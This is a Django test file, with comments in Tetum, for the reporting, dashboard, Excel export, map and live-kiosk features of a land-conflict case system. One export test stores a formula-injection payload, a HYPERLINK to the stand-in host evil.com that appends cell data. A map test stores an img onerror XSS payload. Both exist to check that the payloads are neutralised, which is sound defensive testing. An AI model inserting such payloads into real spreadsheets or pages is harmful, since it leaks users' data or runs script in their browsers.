from io import BytesIO
from django.test import TestCase
from django.test.utils import CaptureQueriesContext
from django.core.cache import cache
from django.db import connection
from django.urls import reverse
from django.utils import timezone
from openpyxl import load_workbook
from config.rbac import ADMIN, SUPERADMIN, INVESTIGADOR, ANALISTA, OFISIAL_LEGAL
from config.testing import setup_master, make_user
from custom.models import Munisipiu, TipuKonflitu, TipuEviksaun
from kazu.models import Kazu, UmaKainAfetada, InsidenteEviksaun


class ReportBase(TestCase):
	def setUp(self):
		cache.clear()           # cache (LocMem) la rollback hanesan DB — hamoos atu teste la polui malu
		setup_master()
		self.inv = make_user(INVESTIGADOR)
		self.analista = make_user(ANALISTA)
		self.dil = Munisipiu.objects.get(code='DIL')
		self.liq = Munisipiu.objects.get(code='LIQ')
		self.deslok = TipuKonflitu.objects.get(code='GOV-RAI-ESTADU')        # tipu eviksaun
		self.tradisional = TipuKonflitu.objects.get(code='KOM-KOM')
		hoje = timezone.localdate()
		# 3 kazu Dili, 1 Liquiçá, 1 rascunho (la tama), 1 kanseladu (la tama)
		for i, (mun, status, tipu, urj) in enumerate([
				(self.dil, 'SYNCED', self.deslok, True), (self.dil, 'VERIFIED', self.tradisional, False),
				(self.dil, 'COMPLETED', self.deslok, False), (self.liq, 'APPROVED', self.tradisional, False),
				(self.liq, 'DRAFT', self.deslok, False), (self.liq, 'CANCELED', self.deslok, False)]):
			k = Kazu.objects.create(munisipiu=mun, status=status, created_by=self.inv, kode=f'T-{i}', urjente=urj,
				data_relatoriu=hoje, latitude=-8.55, longitude=125.57, konsentimentu=True)
			k.tipu_konflitu.set([tipu])
			UmaKainAfetada.objects.create(kazu=k, uma_kain=10, total_ema=40, mane=20, feto=20, labarik=15)
		InsidenteEviksaun.objects.create(kazu=Kazu.objects.get(kode='T-3'), tipu_eviksaun=TipuEviksaun.objects.first())


class DashTest(ReportBase):
	def test_investigador_labele_asesu(self):
		self.client.force_login(self.inv)
		for name in ('report-dash', 'report-chart', 'report-mapa', 'report-list', 'report-export-excel'):
			self.assertEqual(self.client.get(reverse(name)).status_code, 403, name)
		self.assertEqual(self.client.get('/api/report/kazu/mun/').status_code, 403)

	def test_papel_dashboard_bele_asesu(self):
		for role in (SUPERADMIN, ADMIN, ANALISTA, OFISIAL_LEGAL):
			self.client.force_login(make_user(role, email=f'{role}.dash@teste.tl'))
			self.assertEqual(self.client.get(reverse('report-dash')).status_code, 200)

	def test_kontador(self):
		self.client.force_login(self.analista)
		r = self.client.get(reverse('report-dash'))
		self.assertEqual(r.context['total'], 4)                 # la konta rascunho no kanseladu
		self.assertEqual(r.context['tot_uma_kain'], 40)
		self.assertEqual(r.context['tot_remata'], 1)
		self.assertEqual(r.context['tot_urjente'], 1)
		self.assertEqual(r.context['tot_aktivu'], 2)             # SYNCED deslok + APPROVED ho insidente
		mun = {m.code: n for m, n in r.context['objects3']}
		self.assertEqual(mun['DIL'], 3)
		self.assertEqual(mun['LIQ'], 1)

	def test_filtru_munisipiu(self):
		self.client.force_login(self.analista)
		r = self.client.get(reverse('report-dash'), {'munisipiu': self.liq.pk})
		self.assertEqual(r.context['total'], 1)

	def test_dashboard_query_count_konstante(self):
		# Regresaun: grupu = GROUP BY ida (la'ós loop filter-count). Númeru query la tenke aumenta
		# bainhira kazu aumenta — se la'ós, karik loop filter-count mak tama fali.
		# cache.clear() molok kada medisaun: atu kalkula duni (la'ós simu rezultadu tuan iha cache).
		self.client.force_login(self.analista)
		hoje = timezone.localdate()
		cache.clear()
		with CaptureQueriesContext(connection) as c1:
			self.client.get(reverse('report-dash'))
		for i in range(40):
			k = Kazu.objects.create(munisipiu=self.dil, status='VERIFIED', created_by=self.inv, kode=f'Q-{i}',
				data_relatoriu=hoje, konsentimentu=True)
			k.tipu_konflitu.set([self.tradisional])
			UmaKainAfetada.objects.create(kazu=k, uma_kain=1, total_ema=2, mane=1, feto=1)
		cache.clear()
		with CaptureQueriesContext(connection) as c2:
			self.client.get(reverse('report-dash'))
		# Toleránsia ki'ik (ex. prefetch pajina): query labele kresi tuir númeru kazu.
		self.assertLessEqual(len(c2.captured_queries), len(c1.captured_queries) + 2,
			f'query kresi: {len(c1.captured_queries)} → {len(c2.captured_queries)}')

	def test_dashboard_cache_la_rekalkula(self):
		# Rekesta daruak ho filtru hanesan: simu husi cache, la halo query kalkula.
		self.client.force_login(self.analista)
		cache.clear()
		self.client.get(reverse('report-dash'))                  # prense cache
		with CaptureQueriesContext(connection) as c:
			self.client.get(reverse('report-dash'))              # simu husi cache
		self.assertLess(len(c.captured_queries), 10, f'cache la uza: {len(c.captured_queries)} query')

	def test_lista_klik_numeru(self):
		self.client.force_login(self.analista)
		r = self.client.get(reverse('report-mun-list', args=[self.dil.pk]))
		self.assertEqual(len(r.context['objects']), 3)
		r = self.client.get(reverse('report-status-list', args=['COMPLETED']))
		self.assertEqual(len(r.context['objects']), 1)
		r = self.client.get(reverse('report-tipu-list', args=[self.deslok.pk]))
		self.assertEqual(len(r.context['objects']), 2)


class APITest(ReportBase):
	def test_api_mun_no_mapa(self):
		self.client.force_login(self.analista)
		d = self.client.get('/api/report/kazu/mun/').json()
		self.assertEqual(dict(zip(d['label'], d['obj']))['Dili'], 3)
		m = self.client.get('/api/report/kazu/mapa/').json()
		total = {x['code']: x['total'] for x in m['munisipiu']}
		self.assertEqual(total['DIL'], 3)                        # regresaun: order_by() iha GROUP BY
		self.assertEqual(len(m['pins']), 4)

	def test_api_tendensia_no_afetadu(self):
		self.client.force_login(self.analista)
		t = self.client.get('/api/report/kazu/tendensia/').json()
		self.assertEqual(len(t['label']), 12)
		self.assertEqual(t['total'][-1], 4)
		a = self.client.get('/api/report/kazu/afetadu/').json()
		self.assertEqual(dict(zip(a['label'], a['mane']))['Dili'], 60)


class ExportTest(ReportBase):
	def test_excel(self):
		self.client.force_login(self.analista)
		r = self.client.get(reverse('report-export-excel'), {'munisipiu': self.dil.pk})
		self.assertEqual(r.status_code, 200)
		self.assertIn('spreadsheetml', r['Content-Type'])
		ws = load_workbook(BytesIO(r.content)).active
		self.assertEqual(ws.max_row, 4)                          # header + 3 kazu Dili
		self.assertEqual(ws['A2'].value[:2], 'T-')

	def test_excel_kolun_rbr_sein_kontaktu(self):
		from kazu.models import KazuSegimentu
		k = Kazu.objects.filter(munisipiu=self.dil).exclude(status__in=['DRAFT', 'CANCELED']).first()
		k.eviksaun_akontese, k.portavos_kontaktu = 'SIN', '77009988'      # kampu seksaun (KazuEviksaun / KazuPortavos)
		k.save()
		KazuSegimentu.objects.create(kazu=k, status_rezolusaun='SEIDAUK', fokal_telemovel='77112233')
		self.client.force_login(self.analista)
		ws = load_workbook(BytesIO(self.client.get(reverse('report-export-excel'), {'munisipiu': self.dil.pk}).content)).active
		kab = [c.value for c in ws[1]]
		self.assertEqual(kab[:3], ['Identifikasaun kazu', 'Kazu nia numero', 'Numero Referensia Kazu (auto)'])   # kolun Airtable
		self.assertEqual(kab.count('Status Kazu'), 1)
		valores = [str(c.value) for row in ws.iter_rows(min_row=2) for c in row]
		self.assertIn('Seidauk resolve', valores)
		self.assertNotIn('77009988', valores)                      # kontaktu ema la sai
		self.assertNotIn('77112233', valores)
		# Admin haree kontaktu (formatu kompletu ba import fali)
		self.client.force_login(make_user(ADMIN, email='adm2@teste.tl'))
		ws = load_workbook(BytesIO(self.client.get(reverse('report-export-excel'), {'munisipiu': self.dil.pk}).content)).active
		self.assertIn('77112233', [str(c.value) for row in ws.iter_rows(min_row=2) for c in row])


	def test_excel_la_iha_formula_injection(self):
		# Seguransa (CWE-1236): dadus utilizador ne'ebé hahú ho = + - @ labele sai fórmula Excel
		k = Kazu.objects.filter(munisipiu=self.dil).exclude(status__in=['DRAFT', 'CANCELED']).first()
		k.titulu = '=HYPERLINK("http://evil.com?x="&A1,"klik")'
		k.observasaun = '@SUM(1+1)'
		k.save()
		self.client.force_login(make_user(ADMIN, email='adm3@teste.tl'))
		ws = load_workbook(BytesIO(self.client.get(reverse('report-export-excel'), {'munisipiu': self.dil.pk}).content)).active
		for row in ws.iter_rows(min_row=2):
			for c in row:
				self.assertNotEqual(c.data_type, 'f', f'{c.coordinate} sai fórmula: {c.value!r}')
				if isinstance(c.value, str) and 'HYPERLINK' in c.value:
					self.assertTrue(c.value.startswith("'="), 'payload tenke neutraliza ho apóstrofu')


class MapaTest(ReportBase):
	def test_mapa_pin_no_hotspot(self):
		self.client.force_login(self.analista)
		r = self.client.get(reverse('report-mapa'))
		self.assertEqual(r.status_code, 200)
		self.assertEqual(len(r.context['pontu']['p']), 4)                # rascunho no kanseladu la tama
		self.assertEqual(dict((m.code, n) for m, n in r.context['munobjects'])['DIL'], 3)
		self.assertContains(r, 'L.control.layers')

	def test_popup_escape_anti_xss(self):
		Kazu.objects.filter(kode='T-0').update(kode='<img src=x onerror=alert(1)>')
		self.client.force_login(self.analista)
		r = self.client.get(reverse('report-mapa'))
		self.assertNotIn(b'<img src=x onerror', r.content)
		self.assertIn(b'\\u003Cimg src=x onerror', r.content)          # json_script: la sai husi <script>
		self.assertContains(r, 'function esc(')                          # popup: browser escape testu hotu


class LiveTest(TestCase):
	def setUp(self):
		from django.core.cache import cache
		cache.clear()
		setup_master()
		self.admin = make_user(ADMIN)
		self.inv = make_user(INVESTIGADOR)
		self.analista = make_user(ANALISTA)
		Kazu.objects.create(munisipiu=Munisipiu.objects.get(code='LIQ'), status='VERIFIED', kode='RbR-LIQ-2026-0001',
			created_by=self.inv, konsentimentu=True, latitude='-8.6', longitude='125.3', urjente=True)

	def kria_link(self):
		self.client.force_login(self.admin)
		self.client.post(reverse('report-live-ekran-add'), {'naran': 'Sala reuniaun'})
		url = self.client.session.get('live_link_foun')['url']
		self.client.logout()
		return url.split('/live/')[1].strip('/')

	def test_link_kiosk_la_presiza_login(self):
		token = self.kria_link()
		r = self.client.get(reverse('live-kiosk', args=[token]))
		self.assertEqual(r.status_code, 200)
		self.assertEqual(r['Referrer-Policy'], 'no-referrer')
		d = self.client.get(reverse('live-kiosk-dadus', args=[token])).json()
		self.assertEqual(d['kpi']['total'], 1)
		self.assertEqual(d['kpi']['urjente'], 1)
		self.assertEqual(d['pontu'][0]['kode'], 'RbR-LIQ-2026-0001')
		# Dadus anónimu: la iha naran / email utilizador
		self.assertNotIn(self.inv.email, str(d))

	def test_token_sala_no_kansela(self):
		self.assertEqual(self.client.get(reverse('live-kiosk-dadus', args=['sala'])).status_code, 404)
		token = self.kria_link()
		from report.models import LiveEkran
		ek = LiveEkran.objects.get()
		self.assertNotEqual(ek.token_hash, token)          # token rai hanesan hash
		self.client.force_login(self.admin)
		self.client.post(reverse('report-live-ekran-kansela', args=[ek.pk]))
		self.client.logout()
		self.assertEqual(self.client.get(reverse('live-kiosk', args=[token])).status_code, 404)

	def test_live_staff_no_jestaun(self):
		self.assertEqual(self.client.get(reverse('report-live')).status_code, 302)
		self.client.force_login(self.analista)
		self.assertEqual(self.client.get(reverse('report-live')).status_code, 200)
		self.assertEqual(self.client.get(reverse('report-live-dadus')).status_code, 200)
		self.assertEqual(self.client.get(reverse('report-live-ekran')).status_code, 403)
		self.client.force_login(self.inv)
		self.assertEqual(self.client.get(reverse('report-live')).status_code, 403)


class AdvokasiaTest(ReportBase):
	# Status kazu, tribunál, eviksaun, Governu foti rai: númeru iha Dashboard, gráfiku iha Gráfiku; tabela munisípiu → lista
	def setUp(self):
		super().setUp()
		from kazu.models import KazuSegimentu
		gov = TipuKonflitu.objects.get(code='GOV-RAI-PRIVADU')
		k0, k1, k2 = (Kazu.objects.get(kode=f'T-{i}') for i in range(3))
		k0.tipu_konflitu.add(gov)
		k0.eviksaun_akontese, k0.konsultasaun_molok, k0.uza_forsa, k0.entidade_kategoria = 'SIN', 'LAE', 'SIN', 'GOVERNU'
		k0.save()
		KazuSegimentu.objects.create(kazu=k0, status_rezolusaun='SEIDAUK', tribunal_rejistu='LAE')
		KazuSegimentu.objects.create(kazu=k1, status_rezolusaun='RES_MEDIASAUN', tribunal_rejistu='SIN')
		KazuSegimentu.objects.create(kazu=k2, tribunal_rejistu='DADAUN')
		self.client.force_login(self.analista)

	def test_dashboard_numeru(self):
		r = self.client.get(reverse('report-dash'))
		self.assertEqual(r.status_code, 200)
		d = r.context['adv']
		self.assertEqual(d['n_seidauk'], 3)                      # T-1 rezolve ona (mediasaun) la tama
		self.assertEqual(d['n_tribunal'], 2)                     # Sin + rejistu hela
		self.assertEqual(dict((k, n) for k, _l, n in d['tribunal']), {'LAE': 1, 'DADAUN': 1, '': 1})
		self.assertEqual((d['gov_total'], d['gov_af']['labarik'], d['entidade'][0][0]), (1, 15, 'GOVERNU'))
		self.assertEqual((d['evik_total'], d['evik_af']['uma_kain']), (1, 10))
		self.assertEqual(d['ev_tabela'][2][1:], (1, 0, 0))       # uza forsa: Sin 1
		self.assertContains(r, 'tab-rbr')                        # tabela munisípiu iha dashboard

	def test_grafiku_dadus(self):
		r = self.client.get(reverse('report-chart'))
		self.assertEqual(r.status_code, 200)
		g = r.context['graf']
		self.assertEqual(dict(g['uza_forsa']), {'Sin': 1})
		self.assertContains(r, 'chart_tribunal')

	def test_tabular_no_link_lista(self):
		t = self.client.get(reverse('report-dash')).context['t']
		dil = next(x for x in t['rows'] if x['mun'] == self.dil)
		sel = {(g, str(v)): n for g, v, n in dil['sel']}
		self.assertEqual((sel[('total', 'total')], sel[('trib', 'dadaun')], sel[('rez', 'rezolve')], sel[('evik', 'sin')]), (3, 1, 1, 1))
		for mun, g, v, n in ((self.dil.pk, 'trib', 'dadaun', 1), (0, 'total', 'total', 4), (self.dil.pk, 'tipu', self.deslok.pk, 2)):
			lst = self.client.get(reverse('report-tabular-list', args=[mun, g, v]))
			self.assertEqual(lst.status_code, 200)
			self.assertEqual(lst.context['objects'].paginator.count, n, (g, v))
		self.assertEqual(self.client.get(reverse('report-tabular-list', args=[0, 'xxx', 'y'])).status_code, 404)

	def test_investigador_labele_lista(self):
		self.client.force_login(self.inv)
		self.assertEqual(self.client.get(reverse('report-tabular-list', args=[0, 'total', 'total'])).status_code, 403)


class DadusHanesanTest(AdvokasiaTest):
	# Dashboard Legál, Dashboard Relatóriu no Live: regra tribunál / eviksaun IDA
	def test_legal_no_dashboard_hanesan(self):
		self.client.force_login(make_user(OFISIAL_LEGAL, email='legal.hanesan@teste.tl'))
		leg = self.client.get(reverse('legal-dash'))
		dash = self.client.get(reverse('report-dash'))
		self.assertEqual(leg.context['kpi']['tribunal'], dash.context['adv']['n_tribunal'])
		tr = leg.context['charts']['tribunal']
		self.assertEqual(dict(zip(tr['label'], tr['obj'])), {str(l): n for _k, l, n in dash.context['adv']['tribunal']})

	def test_live_eviksaun(self):
		from django.core.cache import cache
		from report import live
		cache.clear()
		ev = live.kalkula()['evik']
		self.assertEqual((ev['total'], ev['uma_kain']), (1, 10))
		self.assertEqual({x['code']: x['n'] for x in ev['forsa']}, {'SIN': 1})
		self.assertEqual({x['code']: x['n'] for x in ev['konsultasaun']}, {'LAE': 1})

	def test_menu_anchor(self):
		from config.menu import menu_for
		urls = [i['url'] for i in menu_for(ADMIN)]
		self.assertIn(reverse('report-chart') + '#advokasia', urls)
		self.assertIn(reverse('report-dash') + '#tabular', urls)


class TipuTuanTest(ReportBase):
	# tipu la ativu ona maibé kazu uza hela → konta iha dashboard, API gráfiku no Live (la'ós gráfiku mamuk)
	def test_tipu_la_ativu_konta(self):
		TipuKonflitu.objects.filter(pk=self.deslok.pk).update(is_active=False)
		self.client.force_login(self.analista)
		r = self.client.get(reverse('report-dash'))
		self.assertEqual({t.pk: n for t, n in r.context['objects2']}[self.deslok.pk], 2)
		d = self.client.get('/api/report/kazu/tipu/').json()
		self.assertEqual(dict(zip(d['label'], d['obj']))[self.deslok.name], 2)
		from report.live import kalkula
		self.assertIn({'name': self.deslok.name, 'n': 2}, kalkula()['tipu'])
